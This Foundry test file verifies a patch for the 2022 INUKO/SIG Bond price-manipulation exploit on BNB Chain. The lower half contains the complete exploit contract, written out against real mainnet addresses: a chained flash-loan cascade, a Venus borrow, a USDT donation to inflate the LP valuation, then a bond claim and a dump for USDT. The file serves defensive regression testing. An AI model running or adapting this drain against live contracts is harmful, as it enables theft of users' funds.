// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the INUKO / SIG Bond exploit (BSC, Oct 2022).
//
// The fix (patch/fix.diff): Bond.LpToToken() and Bond.TokenToLP() read the non-INUKO
// side of the pair from getReserves() instead of the pair's live balanceOf. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/Bond.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// The attack is the Playground's exploit contract (INUKODrain: the attack of
// test/INUKO_exp.sol split into seed() = LP + flash-loan cascade + buyBond + skim + repay,
// and attack() = claim + the three INUKO -> USDT dumps), copied below with its interfaces
// renamed so they cannot clash with forge-std.
//
// Run: _shared/run_poc.sh 2022-10-INUKO_exp --match-path test/INUKO_patch.sol -vv

interface IBondView {
    function buyBond(uint256 lpAmount, uint256 bondId) external;
    function claim(uint256 index) external;
    function bondData(uint256 id) external view returns (uint256 amount, uint256 bondMetadataId, uint256 releaseTimeStamp);
    function bondList(uint256 id)
        external
        view
        returns (
            string memory name,
            uint256 weight,
            address lpToken,
            uint256 sigBalance,
            uint256 sigBalanceUpperCap,
            uint256 sigBalanceLowerCap,
            uint256 premiumPercentage,
            uint256 lockingPeriod,
            bool isActive
        );
    function LpToToken(address pair, uint256 lpAmount) external view returns (uint256);
    function LpToSig(address pair, uint256 lpAmount) external view returns (uint256);
}

interface IPairView {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function getReserves() external view returns (uint112, uint112, uint32);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function sync() external;
}

interface ITokenView {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

contract INUKOPatchTest is Test {
    address constant BOND = 0x09beDDae85a9b5Ada57a5bd7979bb7b3dd08B538;
    address constant PAIR = 0xD50B9Bcd8B7D4B791EA301DBCC8318EE854d8B67;
    address constant INUKO_TOKEN = 0xEa51801b8F5B88543DdaD3D1727400c15b209D8f;
    address constant USDT_TOKEN = 0x55d398326f99059fF775485246999027B3197955;
    string constant PATCHED_RUNTIME = "patch/runtime/0x09beddae85a9b5ada57a5bd7979bb7b3dd08b538.hex";

    IBondView bondV = IBondView(BOND);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 22_169_169);
        vm.label(BOND, "Bond");
        vm.label(PAIR, "INUKO/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(BOND, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _currentBondId() internal view returns (uint256) {
        return uint256(vm.load(BOND, bytes32(uint256(4)))); // `uint256 private currentBondId` (slot 4)
    }

    /// seed(): LP, flash-loan cascade, USDT donation into the pair, buyBond, skim, repay.
    /// Returns the exploit and the INUKO amount the bond booked.
    function _seed() internal returns (INUKODrain drain, uint256 booked) {
        drain = new INUKODrain();
        uint256 id = _currentBondId();
        vm.deal(address(this), 5 ether);
        drain.seed{value: 5 ether}();
        (booked,,) = bondV.bondData(id);
        vm.warp(block.timestamp + 3 days); // the PoC's warp past the bond lock
    }

    /// Control: on the original Bond the donation inflates the bond ~20x and the dump pays out.
    function test_vulnerable_bondOverpaysAndDrains() public {
        (INUKODrain drain, uint256 booked) = _seed();
        uint256 usdtBefore = ITokenView(USDT_TOKEN).balanceOf(address(drain));
        drain.attack();
        uint256 usdtAfter = ITokenView(USDT_TOKEN).balanceOf(address(drain));
        emit log_named_decimal_uint("vulnerable: bond booked (INUKO)", booked, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT after attack()", usdtAfter, 18);
        assertGt(booked, 50_000e18, "inflated bond");
        assertGt(usdtAfter - usdtBefore, 18_000e18, "attacker profits");
    }

    /// Patched: the same seed() books only the fair amount; the same attack() then reverts
    /// on its first 25,000-INUKO dump and the Bond keeps its INUKO.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (INUKODrain drain, uint256 booked) = _seed();
        emit log_named_decimal_uint("patched: bond booked (INUKO)", booked, 18);
        assertLt(booked, 3_000e18, "bond booked at the fair value, not the donated one");

        uint256 bondInukoBefore = ITokenView(INUKO_TOKEN).balanceOf(BOND);
        uint256 usdtBefore = ITokenView(USDT_TOKEN).balanceOf(address(drain)); // seed() change, not profit
        vm.expectRevert(bytes("TransferHelper: TRANSFER_FROM_FAILED"));
        drain.attack();
        assertEq(ITokenView(INUKO_TOKEN).balanceOf(BOND), bondInukoBefore, "Bond keeps its INUKO");
        assertEq(ITokenView(USDT_TOKEN).balanceOf(address(drain)), usdtBefore, "no USDT gained");
        emit log_named_decimal_uint("patched: Bond INUKO kept", ITokenView(INUKO_TOKEN).balanceOf(BOND), 18);
    }

    /// Patched: an honest bond is priced from the reserves, a direct USDT donation does not
    /// move that price, and claim() pays the booked amount after the lock.
    function test_patched_honestBondFairAndDonationProof() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 lp = 500e18;
        deal(PAIR, alice, lp); // balance only; totalSupply is read from the pair as is

        (uint112 r0,,) = IPairView(PAIR).getReserves(); // token0 = USDT
        uint256 fairUsdt = uint256(r0) * 2 * lp / IPairView(PAIR).totalSupply();
        assertEq(bondV.LpToToken(PAIR, lp), fairUsdt, "LP valued from the USDT reserve");

        // A donation raises USDT.balanceOf(pair) but not the reserves: the price does not move.
        deal(USDT_TOKEN, address(this), 1_000_000e18);
        ITokenView(USDT_TOKEN).transfer(PAIR, 1_000_000e18);
        assertEq(bondV.LpToToken(PAIR, lp), fairUsdt, "donation does not move the LP value");

        (,,,,,, uint256 premium,,) = bondV.bondList(0);
        uint256 expected = bondV.LpToSig(PAIR, lp) * premium / 10_000;
        uint256 id = _currentBondId();
        vm.startPrank(alice);
        IPairView(PAIR).approve(BOND, lp);
        bondV.buyBond(lp, 0);
        (uint256 booked,,) = bondV.bondData(id);
        assertEq(booked, expected, "bond booked at the reserve-based value");
        emit log_named_decimal_uint("honest: 500 LP valued at (USDT)", fairUsdt, 18);
        emit log_named_decimal_uint("honest: bond booked (INUKO)", booked, 18);

        vm.warp(block.timestamp + 3 days);
        bondV.claim(0);
        vm.stopPrank();
        uint256 got = ITokenView(INUKO_TOKEN).balanceOf(alice);
        emit log_named_decimal_uint("honest: INUKO received at claim", got, 18);
        assertGt(got, 0, "claim pays out");
        assertLe(got, booked, "never more than booked");

        // Donating and then sync()ing raises the USDT reserve, but getAmountsIn converts from
        // the same reserves, so the INUKO value of the LP does not grow (and the USDT is gone).
        uint256 sigBefore = bondV.LpToSig(PAIR, lp);
        deal(USDT_TOKEN, address(this), 4_000_000e18);
        ITokenView(USDT_TOKEN).transfer(PAIR, 4_000_000e18);
        IPairView(PAIR).sync();
        uint256 sigAfter = bondV.LpToSig(PAIR, lp);
        emit log_named_decimal_uint("honest: LpToSig before donate+sync", sigBefore, 18);
        emit log_named_decimal_uint("honest: LpToSig after donate+sync", sigAfter, 18);
        assertLe(sigAfter, sigBefore, "donate + sync does not raise the bond value");
    }
}

interface IInukoToken {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external;
    function transfer(address, uint256) external;
}

interface IInukoBond {
    function buyBond(uint256 lpAmount, uint256 bondId) external;
    function claim(uint256 index) external;
}

interface IVToken {
    function mint(uint256 mintAmount) external;
    function mint() external payable;
    function redeemUnderlying(uint256 redeemAmount) external;
    function borrow(uint256 borrowAmount) external;
    function repayBorrow(uint256 repayAmount) external;
}

interface IUnitroller {
    function enterMarkets(address[] calldata vTokens) external;
    function getAccountLiquidity(address account) external returns (uint256, uint256, uint256);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;

    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB, uint256 liquidity);
}

interface IPair {
    function skim(address to) external;
    function balanceOf(address) external view returns (uint256);
    function approve(address spender, uint256 amount) external;
}

interface IDVM {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
    function _BASE_TOKEN_() external view returns (address);
    function _QUOTE_TOKEN_() external view returns (address);
}

contract INUKODrain {
    IInukoToken constant INUKO = IInukoToken(0xEa51801b8F5B88543DdaD3D1727400c15b209D8f);
    IInukoToken constant USDT = IInukoToken(0x55d398326f99059fF775485246999027B3197955);
    IInukoToken constant WBNB = IInukoToken(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IInukoToken constant BUSD = IInukoToken(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
    IInukoToken constant ETH = IInukoToken(0x2170Ed0880ac9A755fd29B2688956BD959F933F8);
    IInukoToken constant BTCB = IInukoToken(0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c);
    IRouter constant Router = IRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
    IPair constant Pair = IPair(0xD50B9Bcd8B7D4B791EA301DBCC8318EE854d8B67);
    IVToken constant vBNB = IVToken(0xA07c5b74C9B40447a954e1466938b865b6BBea36);
    IVToken constant vBUSD = IVToken(0x95c78222B3D6e262426483D42CfA53685A67Ab9D);
    IVToken constant vETH = IVToken(0xf508fCD89b8bd15579dc79A6827cB4686A3592c8);
    IVToken constant vBTC = IVToken(0x882C173bC7Ff3b7786CA16dfeD3DFFfb9Ee7847B);
    IVToken constant vUSDT = IVToken(0xfD5840Cd36d94D7229439859C0112a4185BC0255);
    IUnitroller constant unitroller = IUnitroller(0xfD36E2c2a6789Db23113685031d7F16329158384);
    IInukoBond constant bond = IInukoBond(0x09beDDae85a9b5Ada57a5bd7979bb7b3dd08B538);

    address constant dodo1 = 0xDa26Dd3c1B917Fbf733226e9e71189ABb4919E3f;
    address constant dodo2 = 0x0fe261aeE0d1C4DFdDee4102E82Dd425999065F4;
    address constant dodo3 = 0xD7B7218D778338Ea05f5Ecce82f86D365E25dBCE;
    address constant dodo4 = 0xFeAFe253802b77456B4627F8c2306a9CeBb5d681;
    address constant dodo5 = 0x7A3F460F37AE8A8FF2C2440B8A8ee784cCD0B543;
    address constant dodo6 = 0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A;
    address constant dodo7 = 0x9BA8966B706c905E594AcbB946Ad5e29509f45EB;
    address constant dodo8 = 0x26d0c625e5F5D6de034495fbDe1F6e9377185618;

    IInukoToken token1;
    IInukoToken token2;
    uint256 amount1;
    uint256 amount2;
    uint256 amount3;
    uint256 amount4;
    uint256 amount5;
    uint256 amount6;
    uint256 amount7;
    uint256 amount8;
    uint256 amount9;
    uint256 amount10;
    uint256 amount11;
    uint256 amount12;
    uint256 amount13;
    uint256 amount14;
    uint256 amount15;
    uint256 amount16;

    // UNRECORDED prep — mirrors testExploit() up to and including the flash-loan
    // cascade + venusLendingAndRepay (which does buyBond + skim + repay). Funded
    // with 5 BNB by setup.fundAttackerWei (forwarded as msg.value from the setup
    // rawCall, hence payable).
    function seed() external payable {
        address(WBNB).call{value: 5 ether}("");
        addLiquidity();
        buyBond();
    }

    // RECORDED entrypoint — mirrors claimAndSell() (test steps after vm.warp).
    // The release lock is cleared by a setup storeSlot patch (the playground
    // replays at a single timestamp, so the test's +3-day warp can't be applied).
    function attack() external {
        bond.claim(0);
        INUKO.approve(address(Router), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(INUKO);
        path[1] = address(USDT);
        // TX LIMIT — split across three swaps, verbatim from the test.
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            25_000 * 1e18, 0, path, address(this), block.timestamp
        );
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            25_000 * 1e18, 0, path, address(this), block.timestamp
        );
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            INUKO.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    function addLiquidity() internal {
        WBNB.approve(address(Router), type(uint256).max);
        address[] memory path = new address[](3);
        path[0] = address(WBNB);
        path[1] = address(USDT);
        path[2] = address(INUKO);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WBNB.balanceOf(address(this)) / 2, 0, path, address(this), block.timestamp
        );

        address[] memory path1 = new address[](2);
        path1[0] = address(WBNB);
        path1[1] = address(USDT);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WBNB.balanceOf(address(this)), 0, path1, address(this), block.timestamp
        );

        USDT.approve(address(Router), type(uint256).max);
        INUKO.approve(address(Router), type(uint256).max);
        Router.addLiquidity(
            address(USDT),
            address(INUKO),
            USDT.balanceOf(address(this)),
            INUKO.balanceOf(address(this)),
            0,
            0,
            address(this),
            block.timestamp
        );

        Pair.approve(address(bond), type(uint256).max);
    }

    function buyBond() internal {
        token1 = IInukoToken(IDVM(dodo1)._BASE_TOKEN_());
        token2 = IInukoToken(IDVM(dodo1)._QUOTE_TOKEN_());
        amount1 = token1.balanceOf(dodo1);
        amount2 = token2.balanceOf(dodo1);
        IDVM(dodo1).flashLoan(amount1, amount2, address(this), new bytes(1)); // WBNB USDT
    }

    function DPPFlashLoanCall(
        address sender,
        uint256 baseAmount,
        uint256 quoteAmount,
        bytes calldata data
    ) external payable {
        if (msg.sender == dodo1) {
            WBNB_BUSD_Pair_Loan();
        } else if (msg.sender == dodo2) {
            ETH_USDT_Pair_Loan1();
        } else if (msg.sender == dodo3) {
            WBNB_USDT_Pair_Loan();
        } else if (msg.sender == dodo4) {
            BTCB_BUSD_Pair_Loan();
        } else if (msg.sender == dodo5) {
            ETH_USDT_Pair_Loan2();
        } else if (msg.sender == dodo6) {
            ETH_BUSD_Pair_Loan();
        } else if (msg.sender == dodo7) {
            BTCB_USDT_Pair_Loan();
        } else if (msg.sender == dodo8) {
            venusLendingAndRepay();
            BTCB.transfer(dodo8, amount15);
            USDT.transfer(dodo8, amount16);
        }
    }

    function WBNB_BUSD_Pair_Loan() internal {
        token1 = IInukoToken(IDVM(dodo2)._BASE_TOKEN_());
        token2 = IInukoToken(IDVM(dodo2)._QUOTE_TOKEN_());
        amount3 = token1.balanceOf(dodo2);
        amount4 = token2.balanceOf(dodo2);
        IDVM(dodo2).flashLoan(amount3, amount4, address(this), new bytes(1));
        WBNB.transfer(dodo1, amount1);
        USDT.transfer(dodo1, amount2);
    }

    function ETH_USDT_Pair_Loan1() internal {
        token1 = IInukoToken(IDVM(dodo3)._BASE_TOKEN_());
        token2 = IInukoToken(IDVM(dodo3)._QUOTE_TOKEN_());
        amount5 = token1.balanceOf(dodo3);
        amount6 = token2.balanceOf(dodo3);
        IDVM(dodo3).flashLoan(amount5, amount6, address(this), new bytes(1));
        WBNB.transfer(dodo2, amount3);
        BUSD.transfer(dodo2, amount4);
    }

    function WBNB_USDT_Pair_Loan() internal {
        token1 = IInukoToken(IDVM(dodo4)._BASE_TOKEN_());
        token2 = IInukoToken(IDVM(dodo4)._QUOTE_TOKEN_());
        amount7 = token1.balanceOf(dodo4);
        amount8 = token2.balanceOf(dodo4);
        IDVM(dodo4).flashLoan(amount7, amount8, address(this), new bytes(1));
        ETH.transfer(dodo3, amount5);
        USDT.transfer(dodo3, amount6);
    }

    function BTCB_BUSD_Pair_Loan() internal {
        token1 = IInukoToken(IDVM(dodo5)._BASE_TOKEN_());
        token2 = IInukoToken(IDVM(dodo5)._QUOTE_TOKEN_());
        amount9 = token1.balanceOf(dodo5);
        amount10 = token2.balanceOf(dodo5);
        IDVM(dodo5).flashLoan(amount9, amount10, address(this), new bytes(1));
        WBNB.transfer(dodo4, amount7);
        USDT.transfer(dodo4, amount8);
    }

    function ETH_USDT_Pair_Loan2() internal {
        token1 = IInukoToken(IDVM(dodo6)._BASE_TOKEN_());
        token2 = IInukoToken(IDVM(dodo6)._QUOTE_TOKEN_());
        amount11 = token1.balanceOf(dodo6);
        amount12 = token2.balanceOf(dodo6);
        IDVM(dodo6).flashLoan(amount11, amount12, address(this), new bytes(1));
        BTCB.transfer(dodo5, amount9);
        BUSD.transfer(dodo5, amount10);
    }

    function ETH_BUSD_Pair_Loan() internal {
        token1 = IInukoToken(IDVM(dodo7)._BASE_TOKEN_());
        token2 = IInukoToken(IDVM(dodo7)._QUOTE_TOKEN_());
        amount13 = token1.balanceOf(dodo7);
        amount14 = token2.balanceOf(dodo7);
        IDVM(dodo7).flashLoan(amount13, amount14, address(this), new bytes(1)); // WBNB BUSD
        ETH.transfer(dodo6, amount11);
        USDT.transfer(dodo6, amount12);
    }

    function BTCB_USDT_Pair_Loan() internal {
        token1 = IInukoToken(IDVM(dodo8)._BASE_TOKEN_());
        token2 = IInukoToken(IDVM(dodo8)._QUOTE_TOKEN_());
        amount15 = token1.balanceOf(dodo8);
        amount16 = token2.balanceOf(dodo8);
        IDVM(dodo8).flashLoan(amount15, amount16, address(this), new bytes(1)); // WBNB BUSD
        ETH.transfer(dodo7, amount13);
        BUSD.transfer(dodo7, amount14);
    }

    function venusLendingAndRepay() public payable {
        uint256 BNBAmount = WBNB.balanceOf(address(this));
        address(WBNB).call(abi.encodeWithSignature("withdraw(uint256)", BNBAmount));
        uint256 BUSDAmount = BUSD.balanceOf(address(this));
        uint256 ETHAmount = ETH.balanceOf(address(this));
        uint256 BTCBAmount = BTCB.balanceOf(address(this));
        address[] memory cTokens = new address[](5);
        cTokens[0] = address(vBNB);
        cTokens[1] = address(vUSDT);
        cTokens[2] = address(vBUSD);
        cTokens[3] = address(vETH);
        cTokens[4] = address(vBTC);
        unitroller.enterMarkets(cTokens);
        vBNB.mint{value: BNBAmount}();
        BUSD.approve(address(vBUSD), type(uint256).max);
        vBUSD.mint(BUSDAmount);
        ETH.approve(address(vETH), type(uint256).max);
        vETH.mint(ETHAmount);
        BTCB.approve(address(vBTC), type(uint256).max);
        vBTC.mint(BTCBAmount);
        (, uint256 amount,) = unitroller.getAccountLiquidity(address(this));

        vUSDT.borrow(amount * 99 / 100);
        USDT.transfer(address(Pair), USDT.balanceOf(address(this)));
        bond.buyBond(Pair.balanceOf(address(this)), 0);
        Pair.skim(address(this));
        USDT.approve(address(vUSDT), type(uint256).max);
        vUSDT.repayBorrow(amount * 99 / 100);
        vBNB.redeemUnderlying(BNBAmount);
        address(WBNB).call{value: address(this).balance}("");
        vBUSD.redeemUnderlying(BUSDAmount);
        vETH.redeemUnderlying(ETHAmount);
        vBTC.redeemUnderlying(BTCBAmount);
    }

    receive() external payable {}
}
